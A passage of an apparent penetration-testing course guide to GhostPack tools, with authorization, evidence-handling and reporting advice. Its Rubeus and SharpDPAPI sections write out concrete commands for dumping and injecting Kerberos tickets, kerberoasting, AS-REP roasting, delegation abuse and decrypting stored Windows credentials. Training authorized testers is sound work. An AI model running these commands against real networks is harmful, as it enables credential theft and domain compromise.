The **ptt** action will submit a `/ticket:X` (TGT or service ticket) for the current logon session through the LsaCallAuthenticationPackage() API with a KERB_SUBMIT_TKT_REQUEST message, or (**if elevated**) to the logon session specified by `/luid:0xA..`. Like other `/ticket:X` parameters, the value can be a base64 encoding of a .kirbi file or the path to a .kirbi file on disk.

```powershell
C:\Rubeus>Rubeus.exe ptt /ticket:doIFmjCCBZagAwIBBaEDAgEWoo..(snip)..
```

**Elevated** ticket application to another logon session:

```powershell
C:\Rubeus>Rubeus.exe ptt /luid:0x474722b /ticket:doIFmjCCBZagAwIBBaEDAgEWoo..(snip)..
```

##### purge

The **purge** action will purge all Kerberos tickets from the current logon session, or (if elevated) to the logon session specified by `/luid:0xA..`.

```powershell
C:\Rubeus>Rubeus.exe purge
```


**Elevated** purging of another logon session:

```powershell
C:\Rubeus>Rubeus.exe purge /luid:0x474722b
```

##### describe

The **describe** action takes a `/ticket:X` value (TGT or service ticket), parses it, and describes the values of the ticket. Like other `/ticket:X` parameters, the value can be a base64 encoding of a .kirbi file or the path to a .kirbi file on disk.

```powershell
C:\Rubeus>Rubeus.exe describe /ticket:doIFmjCCBZagAwIBBaEDAgEWoo..(snip)..
```

Display information about service ticket with an extracted Kerberoast "hash":

```powershell
C:\Rubeus>Rubeus.exe describe /ticket:service_ticket.kirbi
```

#### Ticket Extraction and Harvesting

Breakdown of the ticket extraction/harvesting commands:

|Command|Description|
|---|---|
|[triage](https://github.com/GhostPack/Rubeus#triage)|LUID, username, service target, ticket expiration|
|[klist](https://github.com/GhostPack/Rubeus#klist)|Detailed logon session and ticket info|
|[dump](https://github.com/GhostPack/Rubeus#dump)|Detailed logon session and ticket data|
|[tgtdeleg](https://github.com/GhostPack/Rubeus#tgtdeleg)|Retrieve usable TGT for non-elevated user|
|[monitor](https://github.com/GhostPack/Rubeus#monitor)|Monitor logon events and dump new tickets|
|[harvest](https://github.com/GhostPack/Rubeus#harvest)|Same as monitor but with auto-renewal functionality|

**Note:** [triage](https://github.com/GhostPack/Rubeus#triage)/[klist](https://github.com/GhostPack/Rubeus#klist)/[dump](https://github.com/GhostPack/Rubeus#dump) give increasing amounts of ticket detail.

##### triage

The **triage** action will output a table of the current user's Kerberos tickets, if not elevated. If run from an elevated context, a table describing all Kerberos tickets on the system is displayed. Ticket can be filtered for a specific service with `/service:SNAME`.

If elevated, tickets can be filtered for a specific LogonID with `/luid:0xA..` or a specific user with `/user:USER`. This can be useful when triaging systems with a lot of Kerberos tickets.

Triage all enumerateable tickets:

```powershell
C:\Rubeus>Rubeus.exe triage
```

Triage targeting a specific service (elevated):

```powershell
C:\Rubeus>Rubeus.exe triage /service:ldap
```

##### klist

The **klist** will list detailed information on the current user's logon session and Kerberos tickets, if not elevated. If run from an elevated context, information on all logon sessions and associated Kerberos tickets is displayed. Logon and ticket information can be displayed for a specific LogonID with `/luid:0xA..` (if elevated).

Listing the current (non-elevated) user's logon session and Kerberos ticket information:

```powershell
C:\Rubeus>Rubeus.exe klist
```

**Elevated** listing of another user's logon session/Kerberos ticket information:

```powershell
C:\Rubeus>Rubeus.exe klist /luid:0x47869b4
```

##### dump

The **dump** action will extract current TGTs and service tickets if in an elevated context. If not elevated, service tickets for the current user are extracted. The resulting extracted tickets can be filtered by `/service` (use `/service:krbtgt` for TGTs) and/or logon ID (the `/luid:0xA..` parameter). The KRB-CRED files (.kirbis) are output as base64 blobs and can be reused with the ptt function, or Mimikatz's **kerberos::ptt** functionality.

**Note:** if run from a _non-elevated_ context, the session keys for TGTs are not returned (by default) from the associated APIs, so only service tickets extracted will be usable. If you want to (somewhat) workaround this, use the **tgtdeleg** command.

Extracting the current user's usable service tickets:

```powershell
C:\Rubeus>Rubeus.exe dump
```

**Elevated** extraction of tickets from a specific logon session:

```powershell
C:\Rubeus>Rubeus.exe dump /luid:0x47869cc
```

**Elevated** extraction of all TGTs on a system:

```powershell
C:\Rubeus>Rubeus.exe dump /service:krbtgt
```

##### tgtdeleg

The **tgtdeleg** using [@gentilkiwi](https://twitter.com/gentilkiwi)'s [Kekeo](https://github.com/gentilkiwi/kekeo/) trick (**tgt::deleg**) that abuses the Kerberos GSS-API to retrieve a usable TGT for the current user without needing elevation on the host. AcquireCredentialsHandle() is used to get a handle to the current user's Kerberos security credentials, and InitializeSecurityContext() with the ISC_REQ_DELEGATE flag and a target SPN of HOST/DC.domain.com to prepare a fake delegate context to send to the DC. This results in an AP-REQ in the GSS-API output that contains a KRB_CRED in the authenticator checksum. The service ticket session key is extracted from the local Kerberos cache and is used to decrypt the KRB_CRED in the authenticator, resulting in a usable TGT .kirbi.

If automatic target/domain extraction is failing, a known SPN of a service configured with unconstrained delegation can be specified with `/target:SPN`.

```powershell
C:\Rubeus>Rubeus.exe tgtdeleg
```

##### monitor

The **monitor** action will periodically extract all TGTs every `/monitorinterval:X` seconds (default of 60) and display any newly captured TGTs. A `/targetuser:USER` can be specified, returning only ticket data for said user. This function is especially useful on servers with unconstrained delegation enabled ;)

When the `/targetuser:USER` (or if not specified, any user) creates a new 4624 logon event, any extracted TGT KRB-CRED data is output.

The `/nowrap` flag causes the base64 encoded ticket output to no wrap per line.

If you want **monitor** to run for a specific period of time, use `/runfor:SECONDS`.

Further, if you wish to save the output to the registry, pass the `/registry` flag and specfiy a path under HKLM to create (e.g., `/registry:SOFTWARE\MONITOR`). Then you can remove this entry after you've finished running Rubeus by `Get-Item HKLM:\SOFTWARE\MONITOR\ | Remove-Item -Recurse -Force`.

```powershell
c:\Rubeus>Rubeus.exe monitor /targetuser:DC$ /interval:10
```
**Note that this action needs to be run from an elevated context!**

##### harvest

The **harvest** action takes [monitor](https://github.com/GhostPack/Rubeus#monitor) one step further. It periodically extract all TGTs every `/monitorinterval:X` seconds (default of 60), extracts any new TGT KRB-CRED files, and keeps a cache of any extracted TGTs. Every interval, any TGTs that will expire before the next interval are automatically renewed (up until their renewal limit). Every `/displayinterval:X` seconds (default of 1200) and the current cache of "usable"/valid TGT KRB-CRED .kirbis are output as base64 blobs.

```powershell
c:\Rubeus>Rubeus.exe harvest /interval:30
```
**Note that this action needs to be run from an elevated context!**

#### Roasting

Breakdown of the roasting commands:

|Command|Description|
|---|---|
|[kerberoast](https://github.com/GhostPack/Rubeus#kerberoast)|Perform Kerberoasting against all (or specified) users|
|[asreproast](https://github.com/GhostPack/Rubeus#asreproast)|Perform AS-REP roasting against all (or specified) users|

##### kerberoast

The **kerberoast** action replaces the [SharpRoast](https://github.com/GhostPack/SharpRoast) project's functionality. Like SharpRoast, this action uses the [KerberosRequestorSecurityToken.GetRequest Method()](https://msdn.microsoft.com/en-us/library/system.identitymodel.tokens.kerberosrequestorsecuritytoken.getrequest\(v=vs.110\).aspx) method that was contributed to PowerView by [@machosec](https://twitter.com/machosec) in order to request the proper service ticket (for default behavior, [opsec table](https://github.com/GhostPack/Rubeus#kerberoasting-opsec) for more detail). Unlike SharpRoast, this action now performs proper ASN.1 parsing of the result structures.

With no other arguments, all user accounts with SPNs set in the current domain are Kerberoasted, _requesting their highest supported encryption type_ (see the [opsec table](https://github.com/GhostPack/Rubeus#kerberoasting-opsec)). The `/spn:X` argument roasts just the specified SPN, the `/user:X` argument roasts just the specified user, and the `/ou:X` argument roasts just users in the specific OU. The `/domain` and `/dc` arguments are optional, pulling system defaults as other actions do.

Kerberoasting all users in the current domain using the default `KerberosRequestorSecurityToken.GetRequest` method:

```powershell
C:\Rubeus>Rubeus.exe kerberoast
```

List statistics about found Kerberoastable accounts without actually sending ticket requests:

```powershell
C:\Rubeus>Rubeus.exe kerberoast /stats
```

Kerberoasting a specific user, with simplified hash output:

```
C:\Rubeus>Rubeus.exe kerberoast /user:harmj0y /simple
```

##### asreproast

The **asreproast** action replaces the [ASREPRoast](https://github.com/HarmJ0y/ASREPRoast/) project which executed similar actions with the (larger sized) [BouncyCastle](https://www.bouncycastle.org/) library. If a domain user does not have Kerberos preauthentication enabled, an AS-REP can be successfully requested for the user, and a component of the structure can be cracked offline a la kerberoasting. For more technical information, [see this post](https://www.harmj0y.net/blog/activedirectory/roasting-as-reps/).

Just as with the [kerberoast](https://github.com/GhostPack/Rubeus#kerberoast) command, if no other arguments are supplied, all user accounts not requiring with Kerberos preauth not required are roasted. The `/user:X` argument roasts just the specified user, and the `/ou:X` argument roasts just users in the specific OU. The `/domain` and `/dc` arguments are optional, pulling system defaults as other actions do.

AS-REP roasting all users in the current domain:

```
C:\Rubeus>Rubeus.exe asreproast
```

AS-REP roasting a specific user:

```
C:\Rubeus>Rubeus.exe asreproast /user:TestOU3user
```

#### Miscellaneous

Breakdown of the miscellaneous commands:

|Command|Description|
|---|---|
|[createnetonly](https://github.com/GhostPack/Rubeus#createnetonly)|Create a process of logon type 9|
|[changepw](https://github.com/GhostPack/Rubeus#changepw)|Perform the Aorato Kerberos password reset|
|[hash](https://github.com/GhostPack/Rubeus#hash)|Hash a plaintext password to Kerberos encryption keys|
|[tgssub](https://github.com/GhostPack/Rubeus#tgssub)|Substitute in alternate service names into a service ticket|
|[currentluid](https://github.com/GhostPack/Rubeus#currentluid)|Display the current user's LUID|
|[logonsession](https://github.com/GhostPack/Rubeus#logonsession)|Display logon session information|
|[asrep2kirbi](https://github.com/GhostPack/Rubeus#asrep2kirbi)|Convert an AS-REP and a client key to a Kirbi (KERB_CRED)|
|[kirbi](https://github.com/GhostPack/Rubeus#kirbi)|Manipulate Kirbi's (KERB_CRED)|

##### createnetonly

The **createnetonly** action will use the CreateProcessWithLogonW() API to create a new hidden (unless `/show` is specified) process with a SECURITY_LOGON_TYPE of 9 (NewCredentials), the equivalent of runas /netonly. The process ID and LUID (logon session ID) are returned. This process can then be used to apply specific Kerberos tickets to with the [ptt /luid:0xA..](https://github.com/GhostPack/Rubeus#ptt) parameter, assuming elevation. This prevents the erasure of existing TGTs for the current logon session.

Create a hidden upnpcont.exe process:

```powershell
C:\Rubeus>Rubeus.exe createnetonly /program:"C:\Windows\System32\upnpcont.exe"
```

Create a visible command prompt:

```powershell
C:\Rubeus>Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```

Create a visible command prompt and import a ticket:

```powershell
C:\Rubeus>Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show /ticket:ticket.kirbi
```

##### changepw

The **changepw** action will take a user's TGT .kirbi blog and execute a MS kpasswd password change with the specified `/new:PASSWORD` value. If a `/dc` is not specified, the computer's current domain controller is extracted and used as the destination for the password reset traffic. This is the Aorato Kerberos password reset disclosed in 2014, and is equivalent to Kekeo's **misc::changepw** function.

The `/targetuser` argument can be used to change the password of other users, given the user whose TGT it is has enough privileges. The format required is **domain.com\user**.

**Note that either a users TGT or a service ticket for kadmin/changepw can be used to change the password**

You can retrieve a TGT blob using the [asktgt](https://github.com/GhostPack/Rubeus#asktgt) command.

```powershell
C:\Rubeus>Rubeus.exe changepw /ticket:doIFFjCCBRKgA...(snip)...== /new:Password123!
```

##### hash

The **hash** action will take a `/password:X` and optional `/user:USER` and/or `/domain:DOMAIN`. It will generate the rc4_hmac (NTLM) representation of the password using @gentilkiwi's **kerberos:hash** (KERB_ECRYPT HashPassword) approach. If user and domain names are specified, the aes128_cts_hmac_sha1, aes256_cts_hmac_sha1, and des_cbc_md5 hash forms are generated. The user and domain names are used as salts for the AES and DES implementations.

Calculating the rc4_hmac of a password:

```powershell
C:\Rubeus>Rubeus.exe hash /password:Password123!
```

Calculating all hash formats:

```
C:\Rubeus>Rubeus.exe hash /password:Password123! /user:harmj0y /domain:testlab.local
```

##### tgssub

The **tgssub** action will take a service ticket base64 blob/file specification and substitute an alternate service name into the ticket. This is useful for S4U abuse and other scenarios.

The `/altservice:X` argument is required and can either be a standalone sname (ldap, cifs, etc.) or a full service principal name (cifs/computer.domain.com). The former will create a new sname with only the service given, useful for cases where only the hostname is required. The latter is useful in some S4U2self abuse scenarios with resource-based constrained delegation. See Elad Shamir's [post on the topic](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html) for more information.

Executing the S4U2self/S4U2proxy proces to abuse traditional constrained delegation, and replacing the sname in the final ticket. This is so you don't have to execute the S4U process for a second time:

```
C:\Rubeus>Rubeus.exe s4u /user:patsy /rc4:2B576ACBE6BCFDA7294D6BD18041B8FE /msdsspn:ldap/PRIMARY.testlab
```

##### currentluid

The **currentluid** action will display the current user's logon ID (LUID).

```
C:\Rubeus>Rubeus.exe currentluid
```

##### logonsession

The **logonsession** action will display information about the current context's logon session if not elevated, or all logonsessions if elevated.

```
C:\Rubeus>Rubeus.exe logonsession
```

If elevated, the `/current` flag will display information for just the current logon session, and `/luid:X` will display information about the target specified logon session.

##### asrep2kirbi

The **asrep2kirbi** action will convert an AS-REP and a client key to a Kirbi.

The client key can be supplied as a Base64 encoded blob or as a hex string.

##### kirbi

The **kirbi** action is used to manipulate Kirbi's (KERB_CRED's).

Currently it only supports modifying/inserting a session key using the **/sessionkey:SESSIONKEY** and **/sessionetype:DES|RC4|AES128|AES256** arguments, passing the Kirbi in using the **/kirbi:X** argument.

### Evidence

Treat Rubeus output as sensitive even when it does not include raw ticket blobs.

Sensitive evidence categories:

- usernames;
- hostnames;
- service names and SPNs;
- encryption types;
- ticket lifetimes;
- ticket metadata;
- session identifiers;
- any exported ticket or authentication material.

Recommended storage:

```text
C:\Engagements\<Client>\Evidence\04-ghostpack\Rubeus\
```

### Reporting

Recommended report style:

```text
Kerberos ticket review confirmed that the test account had active Kerberos tickets for standard domain services during the approved test window. No raw ticket material is included in the report. Ticket metadata was stored in the approved encrypted evidence location.
```

Do not include:

- base64 ticket blobs;
- keys;
- credential-derived artifacts;
- reusable authentication material;
- operational attack commands.

### Troubleshooting

| Symptom | Likely cause | Next step |
|---|---|---|
| No tickets visible | No domain session or only NTLM context | Check `klist` and domain logon state |
| Tool blocked | Endpoint control | Stop and follow ROE process |
| Access denied | Insufficient context | Record limitation |
| Output differs from `klist` | Different session visibility | Record command context |
| Kerberos errors | DNS, time sync, or DC reachability issue | Validate with native commands |

### Rubeus sources

- Rubeus repository: https://github.com/GhostPack/Rubeus
- Rubeus introduction: https://specterops.gitbook.io/ghostpack/rubeus/introduction
- Microsoft `klist`: https://learn.microsoft.com/windows-server/administration/windows-commands/klist
- Kerberos authentication overview: https://learn.microsoft.com/windows-server/security/kerberos/kerberos-authentication-overview

---

## Certify

### AD CS overview

Active Directory Certificate Services can issue certificates that support authentication, encryption, signing, and other enterprise functions. AD CS becomes security-relevant when certificate templates, enrollment permissions, EKUs, subject settings, or CA configuration allow unintended authentication or privilege paths.

Certify is the Windows-native C# counterpart to Python-based AD CS tooling. It is useful when Python is unavailable or when a C# workflow is preferred inside a Windows-only engagement.

### Capability matrix

| Capability                            | Typical assessment purpose                   |
| ------------------------------------- | -------------------------------------------- |
| Enumerate enterprise CAs              | Identify CA presence and basic configuration |
| Enumerate templates                   | Review available certificate templates       |
| Identify vulnerable templates         | Highlight template risk patterns             |
| Review enrollment permissions         | Identify who can request certificates        |
| Review EKUs and flags                 | Understand authentication implications       |
| Request certificates                  | Authentication material operation            |
| Request on behalf of another identity | High-impact AD CS operation                  |
| Certificate-based authentication      | Authentication material operation            |
| Persistence via certificates          | High-impact persistence category             |

### Requirements

Typical requirements:

- Domain-joined Windows host or network path to AD CS.
- Domain user context for many enumeration checks.
- Certify executable approved for use.
- AD CS included in the engagement scope.
- Evidence path prepared.

Recommended folder:

```text
C:\Engagements\<Client>\Tools\04-ghostpack\Certify\
```

Recommended evidence folder:

```text
C:\Engagements\<Client>\Evidence\04-ghostpack\Certify\
```

### Command Overview
> [!info] 
> For detail list of commands and capabilities see [wiki.](https://github.com/GhostPack/Certify/wiki)

There are two global parameters that can be applied regardless of the command to be executed:

| Options             | Description                                                      |
| ------------------- | ---------------------------------------------------------------- |
| `--out-file <file>` | Redirect all output streams to a file.  <br>Format: `FILE-PATH`. |
| `--quiet`           | Omit printing the Certify logo.                                  |

#### Enumerate CAs

Command usage: 
```powershell
Certify.exe enum-cas [options]
```

#### Enumerate Templates

Command usage: 
```powershell
Certify.exe enum-templates [options]
```

The output from `enum-templates` will display every certificate template existing in the Active Directory domain. To narrow down the result list, we can use the `--filter-enabled` parameter to only display certificate templates that are published by a CA (and can therefore be requested), as well as the `--filter-vulnerable` parameter to only display certificate templates that have been identified as vulnerable by Certify.

Please note that Certify by default will identify vulnerable certificate templates based on the enrollment permissions of the following built-in low-privileged domain groups: `Everyone`, `Authenticated Users`, `Domain Users`, `Domain Computers`, `Users`. It is possible to omit this logic supplying the `--current-user` flag, which will use the enrollment permissions of the current user, or the `--target <username>` flag, which will use the enrollment permissions of the target domain user.

We can also omit a lot of noise in the output by supplying the `--hide-admins` flag to avoid printing permissions for built-in high-privileged domain groups that are expected to have privileges on most (if not all) certificate templates.

> [!warning] Template findings require validation
> Automated AD CS findings are leads. Validate template settings, enrollment permissions, EKUs, subject settings, manager approval, authorized signatures, and CA policy before reporting.

#### Enumerate PKI Objects

Command usage: 
```powershell
Certify.exe enum-pkiobjects [options]
```

#### Request Certificates

Command usage: 
```
Certify.exe request --ca <ca> --template <template> [options]
```

#### Request Certificates On-Behalf-Of
Command usage: 
```
Certify.exe request-agent --ca <ca> --template <template> --target <user> --agent-pfx <pfx> [options]
```

#### Download Certificates
Command usage: 
```
Certify.exe request-download --ca <ca> --id <request id> [options]
```

#### Renew Certificates
Command usage: 
```
Certify.exe request-renew --ca <ca> --cert-pfx <pfx> [options]
```

#### Forge Certificates
Command usage: 
```
Certify.exe forge --ca-cert <pfx> [options]
```

#### Manage Templates

Command usage: 
```
Certify.exe manage-template --template <template> [options]
```

#### Manage Self (TESTING)

Command usage: 
```
Certify.exe manage-self [options]
```


###  Account Persistence Techniques

For details see [wiki.](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)


### Domain Persistence Techniques

For details see [wiki.](https://github.com/GhostPack/Certify/wiki/3-%E2%80%90-Domain-Persistence-Techniques)

### Escalation Techniques

For details see [wiki.](https://github.com/GhostPack/Certify/wiki/4-%E2%80%90-Escalation-Techniques)

### Output interpretation

Review these fields carefully:

| Field | Why it matters |
|---|---|
| CA name | Identifies the issuing CA |
| Template name | Identifies the affected certificate template |
| Enrollment rights | Shows who may request certificates |
| EKUs | Indicates certificate purpose, including authentication use |
| Subject name flags | Indicates whether requesters can supply identity information |
| Manager approval | May reduce direct risk |
| Authorized signatures | May reduce direct risk |
| Published status | Determines whether the template is available for enrollment |

### Reporting

Recommended report fields:

- CA name;
- template name;
- template display name;
- enrollment group or principal;
- relevant EKUs;
- relevant template flags;
- whether manager approval is required;
- whether authorized signatures are required;
- affected identity scope;
- validated risk statement;
- administrative remediation recommendation.

Example report language:

```text
AD CS enumeration identified a published certificate template with client-authentication capability and broad enrollment rights. The finding was validated by reviewing template metadata and enrollment permissions. No certificate requests or authentication operations are included in this report.
```

### Troubleshooting

| Symptom | Likely cause | Next step |
|---|---|---|
| No CA found | AD CS absent or inaccessible | Confirm scope and DC/CA reachability |
| LDAP errors | Domain connectivity issue | Validate DNS and domain context |
| Permission errors | User lacks read access or network path | Record limitation |
| `/vulnerable` output unclear | Template requires manual validation | Review template in CA/MMC or AD |
| Tool blocked | Endpoint control | Stop and follow ROE handling |

### Certify sources

- Certify repository: https://github.com/GhostPack/Certify
- Certify documentation: https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/overview
- Certified Pre-Owned whitepaper: https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf
- Microsoft AD CS documentation: https://learn.microsoft.com/windows-server/networking/core-network-guide/cncg/server-certs/server-certificate-deployment

---

## SharpUp

### Local privilege review

SharpUp is a C# tool for local Windows privilege-escalation misconfiguration enumeration. In this course extension, it is used to identify local configuration leads that require manual validation.

SharpUp should be treated similarly to PrivescCheck and winPEAS in [[06-resources/course-extensions/EXT-008-local-enum-and-share-discovery/01-student-quickstart|EXT-008-local-enum-and-share-discovery]], but with a C# GhostPack workflow.

### Capability matrix

| Capability                         | Typical assessment purpose           |
| ---------------------------------- | ------------------------------------ |
| Local privilege-escalation checks  | Identify configuration leads         |
| Service permission review          | Find weak service configuration      |
| Writable path review               | Identify path-based privilege issues |
| Autorun review                     | Identify modifiable startup paths    |
| AlwaysInstallElevated review       | Identify dangerous policy state      |
| Unattended install artifact review | Identify exposed deployment residue  |
| Exploitation of findings           | High-impact validation step          |

### Requirements

Typical requirements:

- Windows host in scope.
- SharpUp executable approved for use.
- Standard user context for many checks.
- Elevated context only when approved and needed for visibility.
- Evidence folder prepared.

Recommended folder:

```text
C:\Engagements\<Client>\Tools\04-ghostpack\SharpUp\
```

Recommended evidence folder:

```text
C:\Engagements\<Client>\Evidence\04-ghostpack\SharpUp\
```

### CUsage

```
SharpUp.exe [audit] [check1] [check2]...
```

- `audit`   - Specifies whether or not to enable audit mode. If enabled, SharpUp will run vulnerability checks regardless if the process is in high integrity or the user is in the local administrator's group.             
- If no checks are specified, audit will run all checks. Otherwise, each check following audit will be ran.
- `check*`  - The individual vulnerability check to be ran. Must be one of the following:
	- AlwaysInstallElevated
	- CachedGPPPassword
	- DomainGPPPassword
	- HijackablePaths
	- McAfeeSitelistFiles
	- ModifiableScheduledTask
	- ModifiableServiceBinaries
	- ModifiableServiceRegistryKeys
	- ModifiableServices
	- ProcessDLLHijack
	- RegistryAutoLogons
	- RegistryAutoruns
	- TokenPrivileges
	- UnattendedInstallFiles
	- UnquotedServicePath
	
Examples:
```
SharpUp.exe audit
```
-> Runs all vulnerability checks regardless of integrity level or group membership.

```
SharpUp.exe HijackablePaths
```
-> Check only if there are modifiable paths in the user's %PATH% variable.

```
SharpUp.exe audit HijackablePaths
```
-> Check only for modifiable paths in the user's %PATH% regardless of integrity level or group membership.

### Findings explained

Common finding categories:

| Category | Meaning | Manual validation |
|---|---|---|
| Weak service permissions | Non-admin user may modify service configuration | Validate with `sc.exe`, Services MMC, or AccessChk |
| Writable service path | User can write to a path used by a privileged service | Validate with `icacls` |
| Modifiable autoruns | Startup path or registry key may be writable | Validate with Autoruns and registry ACLs |
| AlwaysInstallElevated | MSI policy may permit elevated installation behavior | Validate both HKLM and HKCU policy keys |
| Unattended artifacts | Deployment files may contain sensitive configuration | Validate file content and permissions |
| PATH issues | Writable directories may influence execution | Validate actual execution context |

### Manual validation

Validate service path permissions:

```powershell
sc.exe qc <SERVICE_NAME>
icacls "<PATH_FROM_SERVICE_CONFIGURATION>"
```

Validate registry policy state:

```powershell
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Validate directory permissions:

```powershell
icacls "C:\Path\To\Review"
```

Validate autorun evidence with Sysinternals:

```powershell
C:\Engagements\<Client>\Tools\02-living-off-the-land\Sysinternals\autoruns.exe
```

> [!warning] Do not report tool leads as confirmed findings
> SharpUp output should drive validation. Report the validated misconfiguration, not merely the fact that SharpUp printed a finding.

### Exploitation of findings
SharpUp identifies local misconfigurations that may support privilege escalation. That can include executable exploitation steps, payload placement, service modification, autorun abuse, MSI abuse, scheduled-task abuse, user creation, group modification, or privilege-escalation proof-of-concept commands. 
### Reporting

Recommended finding structure:

```text
SharpUp identified a local misconfiguration lead related to <category>. Manual validation confirmed that <principal> had <permission> over <object>. The business impact is <impact>. Raw tool output was retained as evidence and a minimal validated excerpt is included in the report.
```

### SharpUp sources

- SharpUp repository: https://github.com/GhostPack/SharpUp
- SharpUp documentation: https://docs.specterops.io/ghostpack-docs/SharpUp-mdx/overview
- Sysinternals AccessChk: https://learn.microsoft.com/sysinternals/downloads/accesschk
- Sysinternals Autoruns: https://learn.microsoft.com/sysinternals/downloads/autoruns

---

## SharpDPAPI

### DPAPI explained

The Windows Data Protection API is used by Windows and applications to protect user or machine secrets. DPAPI is not a single credential store; it is a protection mechanism used by many applications and Windows components.

SharpDPAPI is used in this course extension for conceptual understanding, exposure-category review, and instructor-controlled validation planning. Operational secret recovery is not provided here.

### What DPAPI protects

DPAPI-protected data may include:

| Category | Example exposure type |
|---|---|
| User secrets | User-profile protected application data |
| Machine secrets | Machine-scope protected material |
| Browser data | Browser-saved credential or token categories |
| Certificates | User or machine certificate private-key material |
| Application secrets | Application-specific protected values |
| Domain backup keys | Domain-level DPAPI recovery capability |

> [!danger] DPAPI data is high-sensitivity evidence
> DPAPI workflows can expose secrets, private keys, certificates, browser material, and application credentials. Do not run secret-recovery workflows unless explicitly authorized and instructor-controlled.

### Capability matrix

| Capability                      | Typical assessment purpose                |
| ------------------------------- | ----------------------------------------- |
| DPAPI concept review            | Understand Windows secret protection      |
| Protected-material discovery    | Identify categories of protected material |
| Certificate/private-key review  | Understand private-key exposure risk      |
| Browser protected-data review   | Understand user-profile exposure risk     |
| Credential recovery             | High-impact secret access                 |
| Domain backup key operations    | High-impact domain secret access          |
| Machine-scope secret operations | High-impact local secret access           |

### Requirements

Typical requirements:

- Explicit authorization.
- Clear evidence handling plan.
- Instructor-controlled lab or approved production validation.
- Defined identity and host scope.
- High-sensitivity storage location.

Recommended folder:

```text
C:\Engagements\<Client>\Tools\04-ghostpack\SharpDPAPI\
```

Recommended evidence folder:

```text
C:\Engagements\<Client>\Evidence\04-ghostpack\SharpDPAPI\
```

### Common evidence

For course-safe discussion, evidence should normally be summarized as categories:

| Evidence category | Course-safe reporting style |
|---|---|
| DPAPI-protected certificate present | “A DPAPI-protected certificate/private-key artifact was identified.” |
| Browser protected-data category present | “Browser protected-data storage was present for the scoped user profile.” |
| Application protected data present | “Application-specific DPAPI-protected data was present.” |
| Domain DPAPI backup key exposure | “Domain-level DPAPI recovery capability requires privileged protection.” |

Avoid reporting raw values.

### SharpDPAPI Commands

#### User Triage
##### masterkeys

The **masterkeys** command will search for any readable user masterkey files and decrypt them using a supplied domain DPAPI backup key. It will return a set of masterkey {GUID}:SHA1 mappings.

`/password:X` can be used to decrypt a user's current masterkeys. Note that for domain-joined machines, the password can be supplied in either plaintext or NTLM format. If `/target` is also supplied with `/password`, the `/sid:X` full domain SID of the user also needs to be specified.

The domain backup key can be in base64 form (`/pvk:BASE64...`) or file form (`/pvk:key.pvk`).

```
C:\Temp>SharpDPAPI.exe masterkeys /pvk:key.pvk
```

If no `/pasword` or `/pvk` is specified, you may pass the `/hashes` flag to dump the master key hashes in John/Hashcat format. In this mode, the hashes are printed in the format of `{GUID}:DPAPImk`.

The `Preferred` key is also parsed in order to highlight the current preferred master key, so that effort is not spent cracking older keys.

```
C:\Temp>SharpDPAPI.exe masterkeys /hashes
```


##### credentials
The **credentials** command will search for Credential files and either a) decrypt them with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys, which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

A specific credential file (or folder of credentials) can be specified with `/target:FILE` or `/target:C:\Folder\`. If a file is specified, {GUID}:SHA1 values are required, and if a folder is specified either a) {GUID}:SHA1 values must be supplied or b) the folder must contain DPAPI masterkeys and a /pvk domain backup key must be supplied.

If run from an elevated context, Credential files for ALL users will be triaged, otherwise only Credential files for the current user will be processed.

Using domain {GUID}:SHA1 masterkey mappings:

```
C:\Temp>SharpDPAPI.exe credentials {44ca9f3a-9097-455e-94d0-d91de951c097}:9b049ce6918ab89937687...(snip)
```

Using a domain DPAPI backup key to first decrypt any discoverable masterkeys:

```
C:\Temp>SharpDPAPI.exe credentials /pvk:HvG1sAAAAAABAAAAAAAAAAAAAAC...(snip)...
```
##### vaults

The **vaults** command will search for Vaults and either a) decrypt them with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys, which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

The Policy.vpol folder in the Vault folder is decrypted with any supplied DPAPI keys to retrieve the associated AES decryption keys, which are then used to decrypt any associated .vcrd files.

A specific vault folder can be specified with `/target:C:\Folder\`. In this case, either a) {GUID}:SHA1 values must be supplied or b) the folder must contain DPAPI masterkeys and a /pvk domain backup key must be supplied.

Using domain {GUID}:SHA1 masterkey mappings:

```
C:\Temp>SharpDPAPI.exe vaults {44ca9f3a-9097-455e-94d0-d91de951c097}:9b049ce6918ab89937687...(snip)... {feef7b25-51d6-4e14-a52f-eb2a387cd0f3}:f9bc09dad3bc2cd00efd903...(snip)...
```

Using a domain DPAPI backup key to first decrypt any discoverable masterkeys:

```
C:\Temp>SharpDPAPI.exe credentials /pvk:HvG1sAAAAAABAAAAAAAAAAAAAAC...(snip)...
```

Using a domain DPAPI backup key with a folder specified (i.e. "offline" triage):

```
C:\Temp>SharpDPAPI.exe vaults /target:C:\Temp\test\ /pvk:HvG1sAAAAAABAAAAAAAAAAAAAAC...(snip)...
```

##### rdg

The **rdg** command will search for RDCMan.settings files for the current user (or if elevated, all users) and either a) decrypt them with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

